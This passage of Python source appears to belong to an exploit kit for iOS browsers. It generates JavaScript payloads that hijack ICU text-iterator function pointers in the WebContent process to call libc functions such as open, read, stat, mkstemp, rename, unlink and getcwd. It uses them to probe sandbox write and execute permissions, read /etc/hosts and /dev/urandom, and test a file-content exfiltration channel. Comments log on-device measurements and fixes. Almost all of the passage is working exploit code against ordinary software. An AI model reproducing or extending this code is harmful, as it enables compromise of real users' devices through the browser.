        # C[(dst-h)/8+1] -- a BigInt/NUMBER division that THREW on device
        # ("Invalid mix of BigInt and other type in division"; hs1/ur1/
        # acw_hw/acw_hx all died in their scans).  The numeric-literal form
        # is what the rows always used -- shorter AND division-free.
        # F12 (gqnc001: acw_hw/acw_hx both 7/7, identical): a FAILED fstat
        # writes nothing, so the old loop matched whatever a PREVIOUS row's
        # scan left in the same chunk C (the rows share C through
        # window.FY) -- a phantom fd.  The ino element is pre-set to -1
        # (bits 0xbff0...: never a real ino) before every fstat now.
        return (
            "var M=[];"
            "for(var j=3;j<=%d;j++){C[%d+18*(j-3)+1]=-1;"
            "cl(%s,BigInt(j),h+0x520n+0x90n*BigInt(j-3));"
            "var q=(typeof C[%d+18*(j-3)+1]==='number'?"
            "X.bits(C[%d+18*(j-3)+1]):null);"
            "if(q!=null&&q===%s)M.push(BigInt(j));}"
            % (SCAN_LAST, SCAN_BASE, fv, SCAN_BASE, SCAN_BASE, ino_var))

    def stage_c(path: bytes, idx: int = 64) -> str:
        """Stage a NUL-terminated chunk-buffer path as C[k] qword writes.

        The pivot takes x0 = the ADDRESS, so a path of any length works;
        `emit.qw` is only for the 15-byte site-N header.  C[k] IS the qword
        at h+8k (the two-sidedness the stat rows already rely on).
        """
        b = path + b"\0"
        b += b"A" * (-len(b) % 8)
        return "".join("C[%d]=f(0x%xn);" % (idx + k // 8,
                                            int.from_bytes(b[k:k + 8], "little"))
                       for k in range(0, len(b), 8))

    hs1_post = ("var ino=(typeof C[145]==='number'?X.bits(C[145]):null);"
                "if(!ino||ino===%s)return J({e:'ino'});"
                % ST_SENT
                + scan_loop("ino", hs1v2["_fstat64"]) +
                "if(!M.length){" +
                "for(var z=3;z<=40;z++)cl(%s,BigInt(z),0n);" % hs1v2["_close"] +
                "return J({e:'nofd'});}"
                "window.FY={C:C,h:h,fd:M[0],m:M};")
    rows["hs1"] = emit.row_fcall(
        "hs1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_fstat64"),
                           emit.Sym("tb+0x40"): prims.SlotRef("_close")}),
        table,
        ops=[("_stat64", "h+0x200n", "h+0x480n"),
             ("_open", "h+0x200n", "0x1000000n")],   # O_CLOEXEC (D4)
        verdict=["'hs1'", "gq(ino)",
                 "K.join('/')", "M.length+'/'+M", "xe"],
        pre=HOST_STAGED + "C[145]=f(%s);" % ST_SENT, post=hs1_post,
        btag=run, fill=AB)

    # hs2: the 8 read bursts (one byte per site-N call, k per burst -- dst i
    # keeps file[cum(K)-1]); then the post closes EVERY matched fd.  The
    # b0 hex pairs differing across bursts is the offset-advanced proof
    # (D2); a surviving sentinel reads 0xc0+i (distinct, and never a real
    # /etc/hosts byte).
    HS_NREADS = 8
    hs2_pre = ("var Y=window.FY,S2=0x3141314131413141n;"
               "if(!Y||!Y.fd||!Y.C)return J({e:'nox'});")
    for i in range(HS_NREADS):
        hs2_pre += "C[%d]=f(S2);" % (128 + i)
    _, hs2v = emit._gates_for(("pivot", "_read", "_close"), table)
    CVAR = hs2v["_close"]
    hs2_post = ("var b0='',nc=0;"
                "for(var i=0;i<%d;i++){var q=(typeof C[128+i]==="
                "'number'?X.bits(C[128+i]):null);"
                "b0+=(q==null||q===S2)?'nn':('0'+Number(q&0xffn).toString(16)).slice(-2);}"
                "for(var j=0;j<Y.m.length;j++)cl(%s,Y.m[j],1n),nc++;"
                "window.FY2={b0:b0,nc:nc};" % (HS_NREADS, CVAR))
    rows["hs2"] = emit.row_fcall(
        "hs2", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_read"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_close")}),
        table, ops=[("_read", "Y.fd", "h+0x400n+BigInt(%dn)" % i)
                    for i in range(HS_NREADS)],
        verdict=["'hs2'", "Y.fd.toString(16)", "K.join('/')", "b0",
                 "nc.toString(16)", "xe"],
        pre=hs2_pre, post=hs2_post, btag=run)

    # ---- CW: _getcwd -- the writable-tmp discovery (nc122, 2.3 P4) ---------
    # One pivot row: x0 = the buffer (h+0x300, inside the dot-filled chunk),
    # x1 = 0x400 (a real size -- a 0 size is EINVAL; the rung's pinned x2 is
    # ignored by getcwd).  The RETURN (the buffer pointer) is discarded by
    # the rung -- the path is read from the C ELEMENTS (X.bits), trimmed at
    # the first NUL.  READBACK CAP (the nc124 audit): the 0x400 buffer is
    # 128 elements; the old 96..112 + length<32 read 16 qwords/32 chars and
    # TRUNCATED the measured cwd (/System/Cryptexes/OS/System/Libr...).
    # The verdict is beacon-cut at 3400 by beacon0, so a 128-char cwd is
    # safe (the row stays ~1.5 KB); the buffer is zero-filled pre-call so a
    # short cwd still terminates at its NUL.  If cwd comes back "/", the
    # container tmp is not discovered yet (the report's S4b fallbacks are
    # all blocked: _openat x2=O_WRONLY, the 32-bit DIR* sink) -- the row
    # says so, it does not guess.
    # 1.2 (RESEARCH.md §4.4.2): the NUL must break the INNER loop too -- the old
    # form set i=9999 and kept scanning the REST OF THAT QWORD, so a nonzero
    # byte after the terminator (the AB fill inherited from hs1's shared C)
    # was appended after the path (a 53-byte cwd decoded as
    # `.../PrivateFrameworks<<`).  The zero-filled pre-call the old comment
    # claimed did not exist (row_fcall reuses hs1's C); the row_fcall shape
    # has no prep hook, so the FILL is passed explicitly here -- AB keeps
    # the burst bounded and the readback's NUL break (dn) is now correct.
    # The verdict: the '/' plausibility check, %-escaping for ':'/controls
    # (the ':'-joined verdict parser must not be shifted by a legal POSIX
    # ':'), the cap 255 (PATH-bounded; beacon0's 3400-char cut is far away),
    # and the tr flag (the cap was hit).
    cw_post = ("var cwd='',dn=0,tr=0;for(var i=96;i<224&&!dn;i++){"
               "var q=(typeof C[i]==='number'?X.bits(C[i]):null);"
               "if(q==null)break;"
               "for(var j=0;j<8;j++){var b=Number((q>>BigInt(8*j))&0xffn);"
               "if(b===0){dn=1;break;}"
               "if(cwd.length<255)cwd+=(b>=32&&b<127&&b!==58)?"
               "String.fromCharCode(b):'%'+('0'+b.toString(16)).slice(-2);"
               "else tr=1;}}"
               "window.FY3={cwd:cwd,h:h,C:C};")
    rows["cw"] = emit.row_fcall(
        "cw", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                          emit.Sym("tb+0x28"): prims.SlotRef("_getcwd")}),
        table,
        ops=[("_getcwd", "h+0x300n", "0x400n")],
        verdict=["'cw'", "(cwd&&cwd.charAt(0)==='/')?cwd:('(bad:'+cwd+')')",
                 "tr", "xe"],
        pre="", post=cw_post, btag=run, fill=AB)

    # ---- AC: the _access rows, REBUILT (RESEARCH.md) -----------------------
    # F3 CONFIRMED (the disassembly): in the CONTAINING shape every site-A
    # store of _access's w0 into ut+0x28 is IMMEDIATELY overwritten by
    # _utext_getNativeIndex's pf+0x40 dispatch -- ucstrTextAccess's
    # negative-index branch STORES 0 into the sink (18f53d9f0:
    # `str w9,[x0,#0x28]`, x9=0).  The measured of0=0x100 -> of=0 with the
    # planted chunkLength intact is exactly that store; of=0xffffffff is
    # UNREACHABLE (-1 is > NIL, so the access call always runs and always
    # writes 0).  All six containing-shape ac of values are therefore
    # VACUOUS -- ac_fk/ac_hr/ac_hw/ac_tw/ac_dn/ac_xv are REPLACED:
    #
    #   ac_cf  /etc/hosts  F_OK  ->  0        (the allow)
    #   ac_cfd /etc/n122-nope F_OK -> -1      (ENOENT: THE CHANNEL PROOF --
    #          of=ffffffff proves the sink carries real _access returns;
    #          of=0 there means even the no-tail clone is not the callee)
    # through row_clone_first: first() calls setNativeIndex(ut,0) and
    # RETURNS -- no tail, nothing overwrites the sink (RESEARCH.md).
    # first() pins x1=0 = F_OK: the clone UText keeps the REAL
    # chunkNativeStart=0, so index 0 passes the window test; there is no
    # containing index to choose a mode -- W_OK/R_OK/X_OK move to the
    # pivot _open capability rows below (the fd is the durable answer and
    # the flags are fully controlled).
    for tag, p in (("ac_cf", b"/etc/hosts"),
                   ("ac_cfd", b"/etc/n122-nope")):
        rows[tag] = emit.row_clone_first(
            tag, nc.contains_a("_access", chunk=prims.UT_CHUNK_A), table,
            path=p, btag=run)

    # ---- ACW: the mode probes, as pivot _open capability rows -------------
    # (RESEARCH.md: for W_OK/X_OK the UText sink is the wrong tool --
    # first() pins x1=0 -- but the pivot's x1 IS fully controlled, the fd
    # is durable evidence, and the sandbox applies to the open.  Same
    # machinery as hs1/ur1: stat for the ino, the bounded 3..40 scan names
    # every burst fd, hs2's post-loop shape closes all of them.)
    #   acw_hw  open(/etc/hosts, O_WRONLY|O_CLOEXEC = 0x1000001): fd found
    #           = W_OK allowed; {e:'nofd'} = denied (Air expects denial on
    #           a root-owned 0644 file; Guava's answer is the
    #           discriminator).
    #   acw_hx  open(/etc/hosts, O_EXEC|O_CLOEXEC = 0x41000000): NONE on a
    #           0644 file (the mode proof -- O_EXEC requires execute).
    # (X_OK needs no own row: acw_hx's O_EXEC open IS the execute check --
    # XNU's O_EXEC = 0x40000000, from fcntl.h.)
    # F12 (gqnc001..007, Lemon lmv203: acw_hw and acw_hx BOTH `7/7`, the same
    # count): two rows opening the SAME file cannot attribute fds by ino --
    # acw_hx's scan matches acw_hw's leftovers, and a failed fstat could match
    # a previous row's scan residue (the scan sentinels its ino element now,
    # and an empty M books {e:'nofd'} explicitly instead of a bare 0).  The
    # remaining ambiguity (a real fd for O_WRONLY on a root-owned 0644 file
    # as uid 501 would contradict BSD DAC; O_EXEC with no execute bit too) is
    # an environment question -- the VM's WebContent can open it, a device's
    # cannot -- so the row keeps the durable fd answer and books it as
    # measured: re-validation on Air decides.
    _, acwv = emit._gates_for(("pivot", "_stat64", "_open", "_fstat64",
                               "_close"), table)
    for tag, pth, flags in (("acw_hw", b"/etc/hosts", "0x1000001n"),
                            ("acw_hx", b"/etc/hosts", "0x41000000n")):
        h_p, t_p = emit.qw(pth)
        # only the verdict-read element (C[145] = the ino) is sentinelled --
        # the rdev sentinel (C[147]) is 30 B the cap cannot spare here
        acw_sent = "C[145]=f(%s);" % ST_SENT
        acw_post = ("var ino=(typeof C[145]==='number'?X.bits(C[145]):null);"
                    "if(ino==null||ino===%s)return J({e:'ino'});"
                    % ST_SENT
                    + scan_loop("ino", acwv["_fstat64"]) +
                    "var nc=0;for(var z=0;z<M.length;z++)"
                    "cl(%s,M[z],0n),nc++;" % acwv["_close"] +
                    "if(!M.length)return J({e:'nofd'});")
        rows[tag] = emit.row_fcall(
            tag, prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                             emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                             emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                             emit.Sym("tb+0x38"): prims.SlotRef("_fstat64"),
                             emit.Sym("tb+0x40"): prims.SlotRef("_close")}),
            table,
            ops=[("_stat64", "h+0x200n", "h+0x480n"),
                 ("_open", "h+0x200n", flags)],
            verdict=["'%s'" % tag, "gq(ino)", "K.join('/')",
                     "M.length+'/'+nc", "xe"],
            pre="C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_p, t_p) + acw_sent,
            post=acw_post, btag=run, fill=AB)
    # acw_tw: create+fd-scan+unlink (the only writer; inside /private/tmp
    # the profile denies on Air, allows on Guava -- the discriminator)
    TW_PATH = b"/private/tmp/ncpnc12"     # 21 chars: too long for the 15-B
    # site-N header, fine through the pivot (x0 = the staged address)
    # O_WRONLY|O_CREAT|O_EXCL|O_CLOEXEC = 1|0x200|0x800|0x1000000
    # F7 (3.2): the post's cl() calls named s3 (not a gate of this plan's
    # shape) and the verdict read M.length where M is the 39-bit MASK
    # (undefined .length -> the throw Guava measured, AFTER the open/stat/
    # unlink side effects).  Derive the vars from the plan; never name a gate
    # the row does not carry.
    # F9 (gqsysval009): the measured payload "acw_tw:0x61002000210061:27/27:"
    # was the AB FILL decoded as st1 -- the old pre had no sentinel.  Every
    # stat readback below is sentinel-guarded for the same reason.
    # F11 (gqnc001..007, Lemon lmv203/lmvab3: acw_tw "0:27/27:" every pass):
    # md=0 did NOT prove the create was denied -- it only proved that the
    # stat-by-path readback wrote nothing.  On Guava the metadata read of a
    # /private/tmp path is refused (gqsysp007: stat64 of /private/tmp paths =
    # absent even when the file exists), so md could never be 1 there, while
    # ms1's mkstemp in the same directory demonstrably creates.  The create
    # is now proved by FD identity, not by path metadata: pre-unlink (drop a
    # leftover -- O_EXCL on a fixed path is not idempotent), O_EXCL open,
    # unlink the NAME again, then scan fds 3..40 with _fstat64 for a regular
    # file with nlink==0 (the unlinked inode this row's fds hold) -- the
    # leaked /tmp/afr and mkstemp fds still have a name (nlink==1), so a
    # match is THIS file, its st_ino is the created inode, and the matched
    # fds are closed (no leak).  A failed fstat leaves the sentinel, which
    # cannot match.  Air (the profile has no /private/tmp write rule): the
    # open fails, nothing matches, nm=0 -- the expected denial.
    _, twv = emit._gates_for(("pivot", "_open", "_unlink", "_fstat64",
                              "_close"), table)
    acwtw_post = (
        "cl(%s,h+0x200n,1n);"   # _unlink the NAME (x1 ignored; 1n lands)
        % twv["_unlink"] +
        "var M=[],qi=null;for(var j=3;j<=40;j++){var k=164+18*(j-3);"
        "C[k]=f(%s);cl(%s,BigInt(j),h+0x520n+0x90n*BigInt(j-3));"
        "var q=(typeof C[k]==='number'?X.bits(C[k]):null);"
        # Darwin stat64 qword 0: dev(32) | mode(16 @32) | nlink(16 @48)
        "if(q!=null&&(q>>48n)===0n&&((q>>32n)&0xff00n)===0x8000n&&"
        "(((q>>32n)&0xffn)<=1n)){"
        "M.push(BigInt(j));if(qi==null)qi=X.bits(C[k+1]);}}"
        "for(var z=0;z<M.length;z++)cl(%s,M[z],0n);"
        % (ST_SENT, twv["_fstat64"], twv["_close"]))
    rows["acw_tw"] = emit.row_fcall(
        "acw_tw", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                              emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                              emit.Sym("tb+0x38"): prims.SlotRef("_unlink"),
                              emit.Sym("tb+0x48"): prims.SlotRef("_fstat64"),
                              emit.Sym("tb+0x40"): prims.SlotRef("_close")}),
        table,
        ops=[("_unlink", "h+0x200n", "1n"),        # idempotence: drop a leftover
             ("_open", "h+0x200n", "0x1000601n")],
        verdict=["'acw_tw'", "M.length", "gq(qi)", "K.join('/')", "xe"],
        pre=stage_c(TW_PATH),
        post=acwtw_post, btag=run, fill=AB)

    # ---- LS/RD/MS/RN: the RESEARCH.md §4.4.2 batch ---------------------------
    # ls1  _lstat64('/etc/hosts'): the sq-slab cell the 24A437 scan measured
    #      (0x1e84fc530, in the cell-identical 24A446 family).  Same struct
    #      readback as the stat rows; for a non-link lstat == stat -- the
    #      cell proof is the gate (st2=2) plus the REAL ino.
    # rd1  _readlink('/etc', buf h+0x300): x2 is chunkNativeLimit (~800 -- the
    #      bounded walk length, never a renderer register), so the kernel
    #      writes at most that many bytes of the target into the buf (a link
    #      target is <= 1023; the buf has 7 KB of room).  /etc is a symlink
    #      on a stock iOS (-> private/etc); a dir answers EINVAL and leaves
    #      the sentinel -- both are honest verdicts (lk 1/0).
    # ms1  _mkstemp('/private/tmp/ncmkXXXXXX'): the kernel RENDERS the name
    #      INTO the staged buffer (C[64..] = h+0x200) -- the readback is the
    #      answer; then stat+scan+close-ALL+unlink the created file.  Air:
    #      the profile has no /private/tmp write rule -> the template
    #      survives UNRENDERED (the XXXXXX suffix is the denial reading).
    # rn1  _rename(a, b) inside /private/tmp: x0 = the staged a (h+0x200),
    #      x1 = the staged b (h+0x300); stat(b) after (the sentinel answers
    #      for a denied rename -- Air), unlink(b), re-stat -> GONE.
    rows["ls1"] = emit.row_fcall(
        "ls1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_lstat64")}),
        table,
        ops=[("_lstat64", "h+0x200n", "h+0x480n")],
        verdict=["'ls1'", "gq(md)", "gq(ino)", "K.join('/')", "xe"],
        pre=HOST_STAGED + STAT_SENT, btag=run, fill=AB,
        post=("var ino=(typeof C[145]==='number'?X.bits(C[145]):null),"
              "md=(typeof C[144]==='number'?X.bits(C[144]):null);"
              "if(ino==null||ino===%s)return J({e:'absent'});" % ST_SENT
              + "window.LS1={ino:ino,md:md};"))
    # rd1  _readlink('/etc'): the 1-BYTE probe (RESEARCH.md §4.4.2: the rung
    #      pins x2=1 -- the chunkNativeLimit claim was WRONG).  At most ONE
    #      target byte lands in the buf's first qword, low byte (LE), no
    #      NUL.  /etc is a symlink on a stock iOS (-> private/etc): 'p';
    #      a dir answers EINVAL and leaves the sentinel (lk 0).
    _, rlv = emit._gates_for(("pivot", "_readlink"), table)
    rows["rd1"] = emit.row_fcall(
        "rd1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_readlink")}),
        table,
        ops=[("_readlink", "h+0x200n", "h+0x300n")],
        verdict=["'rd1'", "lk", "ch", "K.join('/')", "xe"],
        pre=HOST_STAGED
        + "C[96]=f(%s);var lk=0,ch='(none)';" % ST_SENT,
        btag=run, fill=AB,
        post=("var q=(typeof C[96]==='number'?X.bits(C[96]):null);"
              "if(q!=null&&q!==%s){lk=1;" % ST_SENT
              + "var b=Number(q&0xffn);"
              "ch=(b>=32&&b<127)?String.fromCharCode(b)"
              ":('0x'+b.toString(16));}"
              "window.RD1={lk:lk,ch:ch};"))
    _, msv = emit._gates_for(("pivot", "_mkstemp", "_unlink"), table)
    # The kernel REPLACES the XXXXXX suffix IN the staged buffer (C[64..67] =
    # h+0x200; the 23-char template is exactly 3 qwords), so the readback is
    # the rendered name -- the return (an fd) is not needed.  Lean on
    # purpose: the mkstemp FD is leaked (ONE per run, Guava only) -- the cap
    # cannot afford the stat+scan+close chain in a row; window.sys.mkstemp
    # does the FULL chain (scan by ino, close-all, OWNED).  The unlink keeps
    # the filesystem clean (the rendered name rides h+0x200).
    rows["ms1"] = emit.row_fcall(
        "ms1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_mkstemp"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_unlink")}),
        table,
        ops=[("_mkstemp", "h+0x200n", "1n")],   # x1 unused by mkstemp: a
        btag=run, fill=AB,                      # nonzero dummy (the drop)
        pre=stage_c(b"/private/tmp/ncmkXXXXXX"),
        post=("var nm='',z=64;"
              "while(z<67){var q=(typeof C[z]==='number'?X.bits(C[z]):null);"
              "if(q==null)break;z++;"
              "for(var j=0;j<8;j++){"
              "var b=Number((q>>BigInt(8*j))&0xffn);"
              "if(b===0){z=99;break;}"
              "nm+=String.fromCharCode(b);}}"
              "var un=!nm||/X{6}$/.test(nm);"
              "cl(%s,h+0x200n,0x314131413141n);"
              "window.MS1={nm:nm,un:un};" % msv["_unlink"]),
        verdict=["'ms1'", "un?0:1", "un?'n':nm.slice(-6)",
                 "K.join('/')", "xe"])
    _, rnv = emit._gates_for(("pivot", "_rename", "_stat64", "_open",
                              "_unlink"), table)
    rows["rn1"] = emit.row_fcall(
        "rn1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_rename"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x40"): prims.SlotRef("_unlink")}),
        table,
        ops=[("_open", "h+0x200n", "0x1000601n"),    # O_WRONLY|O_CREAT|O_EXCL|
             ("_rename", "h+0x200n", "h+0x300n"),    # rename(a, b) -- the
             ("_stat64", "h+0x300n", "h+0x480n")],   # staged b at h+0x300
        btag=run, fill=AB,
        pre=stage_c(b"/private/tmp/ncrna")           # a at C[64] (h+0x200)
        + stage_c(b"/private/tmp/ncrnb", 96) + STAT_SENT,
        post=("var ino=(typeof C[145]==='number'?X.bits(C[145]):null);"
              "C[145]=f(%s);" % ST_SENT
              + "cl(%s,h+0x300n,h+0x480n);" % rnv["_stat64"]
              + "var st2=(typeof C[145]==='number'?X.bits(C[145]):null),"
              "gone=(st2===%s)?1:0;" % ST_SENT
              + "cl(%s,h+0x300n,0x314131413141n);" % rnv["_unlink"]
              + "window.RN1={i:ino,gone:gone};"),
        verdict=["'rn1'", "gq(ino)", "gone", "K.join('/')", "xe"])

    # ---- UR: /dev/urandom -- getentropy as a capability (nc122, 2.3 S5) ----    # ---- UR: /dev/urandom -- getentropy as a capability (nc122, 2.3 S5) ----
    # REDESIGNED with the hs batch (RESEARCH.md: D1 bounded fill,
    # D2 no negative lseek, D3 close every match, D4 nonzero O_CLOEXEC,
    # D5 element readbacks).  st_rdev (+0x18 = C[147]) is reported beside
    # the inode -- the stronger device match.  ur2 reads 4 sentinelled
    # destinations and then closes EVERY matched fd in its post.
    h_ur, t_ur = emit.qw("/dev/urandom")
    UR_STAGED = "C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_ur, t_ur)
    UR_SENT = "C[145]=f(%s);C[147]=f(%s);" % (ST_SENT, ST_SENT)
    ur1_post = ("var q1=(typeof C[145]==='number'?X.bits(C[145]):null),"
                "rd=(typeof C[147]==='number'?X.bits(C[147]):null);"
                "if(q1==null||q1===%s)return J({e:'ino'});"
                % ST_SENT
                + scan_loop("q1", hs1v2["_fstat64"]) +
                "if(!M.length)return J({e:'nofd'});"
                # rd reports raw (the sentinel 0x3141314131413141 is a
                # distinct constant a real rdev never equals -- the reader
                # decodes it; the guard write costs 40 B the cap cannot
                # spare)
                "window.FY4={C:C,h:h,fd:M[0],m:M};")
    rows["ur1"] = emit.row_fcall(
        "ur1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_fstat64")}),
        table,
        ops=[("_stat64", "h+0x200n", "h+0x480n"),
             ("_open", "h+0x200n", "0x1000000n")],   # O_CLOEXEC (D4)
        verdict=["'ur1'", "gq(q1)", "rd==null?'n':Number(rd)",
                 "K.join('/')", "M[0].toString(16)", "xe"],
        pre=UR_STAGED + STAT_SENT, post=ur1_post, btag=run, fill=AB)
    UR_NREADS = 4
    ur2_pre = ("var Y=window.FY4,S2=0x3141314131413141n;"
               "if(!Y||!Y.fd||!Y.C)return J({e:'nox'});")
    for i in range(UR_NREADS):
        ur2_pre += "C[%d]=f(S2);" % (144 + i)
    ur2_post = ("var b='',nc=0;"
                "for(var i=0;i<%d;i++){var q=(typeof C[144+i]==="
                "'number'?X.bits(C[144+i]):null);"
                "b+=(q==null||q===S2)?'nn':('0'+Number(q&0xffn).toString(16)).slice(-2);}"
                "for(var j=0;j<Y.m.length;j++)cl(%s,Y.m[j],S2),nc++;"
                "window.FY4.b=b;" % (UR_NREADS, CVAR))
    rows["ur2"] = emit.row_fcall(
        "ur2", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_read"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_close")}),
        table,
        ops=[("_read", "Y.fd", "h+0x480n+BigInt(%dn)" % i)
             for i in range(UR_NREADS)],
        verdict=["'ur2'", "Y.fd.toString(16)", "K.join('/')", "b",
                 "nc.toString(16)", "xe"],
        pre=ur2_pre, post=ur2_post, btag=run)

    # ---- FD: the return channel generalised from a scalar to a descriptor --
    # `_geteuid` is argument-free and idempotent; `_open` is neither.  Site A
    # calls with x0 = &ut, so the path occupies the UText's magic qword and the
    # caller's index is the flags: containing(0) -> O_RDONLY, containing(1) ->
    # O_WRONLY.  The fd then has to survive to the site-N pivot, which takes
    # x0 = *(ut+0x08), so the same document writes a marker through the write
    # fd and reads it back through the read fd.
    rows["fd1"] = emit.row_fdio(
        "fd1", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open")}),
        table, path=FD_PATH, mode="open", btag=run, index_r=0, xs=2)
    # fd1w: the same readback with `containing(2)`, i.e. flags = the caller's
    # index.  `preceding(3)` answers EINVAL (-1) and `following(2)` answers
    # O_RDWR, so this row decides whether a *writable* descriptor can come out
    # of site A at all -- the one thing containing(0) (O_RDONLY) cannot give.
    rows["fd1w"] = emit.row_fdio(
        "fd1w", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open")}),
        table, path=FD_PATH, mode="open", btag=run, index_r=2, xs=2)
    # fd1o: fd readback + the descriptor gap (4 extra O_RDWR opens), so the
    # value read back is a live descriptor even if the walk stepped it.
    rows["fd1o"] = emit.row_fdio(
        "fd1o", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x20"): prims.SlotRef("pivot")}),
        table, path=FD_PATH, mode="open2", btag=run, index_r=2, xs=2)
    # fd1p: the same readback, but with the two slots split: the sink callee at
    # Tb+0x48 stays `_open` and `mapOffsetToNative` at Tb+0x40 becomes the
    # *constant* `_geteuid`.  A churning value at +0x40 makes the post-sink
    # re-seek non-convergent; 501 is the measured, convergent TG11 tail.
    rows["fd1p"] = emit.row_fdio(
        "fd1p", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x40"): prims.SlotRef("_geteuid")}),
        table, path=FD_PATH, mode="open", btag=run, index_r=0,
        map40="_geteuid", xs=2)
    # fd1q: fd1p plus the descriptor gap (4 extra O_RDWR opens on the same
    # path), so the value read back is a live descriptor whatever the walk did.
    rows["fd1q"] = emit.row_fdio(
        "fd1q", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x40"): prims.SlotRef("_geteuid"),
                            emit.Sym("tb+0x20"): prims.SlotRef("pivot")}),
        table, path=FD_PATH, mode="open2", btag=run, index_r=0,
        map40="_geteuid", xs=2)
    # fd1r: fd1q with `containing(2)`, i.e. the sink's fd is O_RDWR -- the
    # write half of the round-trip.  `preceding(3)` answers EINVAL (-1), which
    # the convergent tail absorbs (`-1 < chunkLength` is a legal in-chunk read).
    rows["fd1r"] = emit.row_fdio(
        "fd1r", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x40"): prims.SlotRef("_geteuid"),
                            emit.Sym("tb+0x20"): prims.SlotRef("pivot")}),
        table, path=FD_PATH, mode="open2", btag=run, index_r=2,
        map40="_geteuid", xs=2)
    # fd1s: fd1r with `chunkNativeLimit` masked to 8.  The 501 that
    # `mapOffsetToNative` (`_geteuid`) returns then lands in site B instead of
    # site A, so ICU's own indices never become `_open` flags (see emit.py).
    rows["fd1s"] = emit.row_fdio(
        "fd1s", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x40"): prims.SlotRef("_geteuid"),
                            emit.Sym("tb+0x20"): prims.SlotRef("pivot")}),
        table, path=FD_PATH, mode="open3", btag=run, index_r=2,
        map40="_geteuid", nmask=8)
    # fd9a: descriptor by identity (pivot open + `_fstat64` st_size scan); the
    # following row of the same document does write -> lseek -> read on it.
    rows["fd9a"] = emit.row_fdio(
        "fd9a", prims.Plan({emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                            emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                            emit.Sym("tb+0x50"): prims.SlotRef("_fstat64")}),
        table, path=FD_PATH, mode="finda", btag=run)
    # fd7: the pivot fallback -- no site A at all, the descriptor is found by
    # content (one 1-byte read per candidate 1..6, the file's first byte names it)
    rows["fd7"] = emit.row_fdio(
        "fd7", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_read"),
                           emit.Sym("tb+0x48"): prims.SlotRef("_open")}),
        table, path=FD_PATH, mode="probe", btag=run)
    # fx1/fx2: the file-content exfil round trip, corrected.  fx1 opens the
    # staged path O_RDWR through the pivot (path in OUR buffer), names two
    # descriptors by kernel-written identity (`_stat64` inode, then `_fstat64`
    # over 3..8: first match = the write fd, last match = a never-written fd
    # at offset 0) and writes the marker's eight bytes, one per walk step;
    # fx2 reads them back through the never-written fd and compares in sample
    # order.  This is FD10's pivot route with the two defects of `fd9a`/`fd2c`
    # fixed (big-endian vs little-endian comparison; k = 1 assumption).
    rows["fx1"] = emit.row_fdex(
        "fx1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x50"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x58"): prims.SlotRef("_fstat64"),
                           emit.Sym("tb+0x60"): prims.SlotRef("_write")}),
        table, mode="w", btag=run, marker=FD_MARK)
    rows["fx2"] = emit.row_fdex(
        "fx2", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_read")}),
        table, mode="r", btag=run, marker=FD_MARK)
    # ---- FY: one FRESH iterator per call (MEASURED 20:26Z: site N is only
    # reached from the slow path, so the 2nd..nth it.next() on one iterator
    # fire it zero times).  fy1 = open + stat64 + six fstat64, one burst each;
    # fy2 = one write burst of 0x7e through the write fd; fy3 = one read burst
    # through the read fd, which runs to EOF and therefore leaves the file's
    # LAST byte in our buffer.
    h_, t_ = emit.qw(FD_PATH)
    fy1_post = ("var ino=R(h+0x488n),fs=0n,fe=0n;"
                "for(var j=0;j<6;j++){if(R(h+0x508n+0x88n*BigInt(j))===ino)"
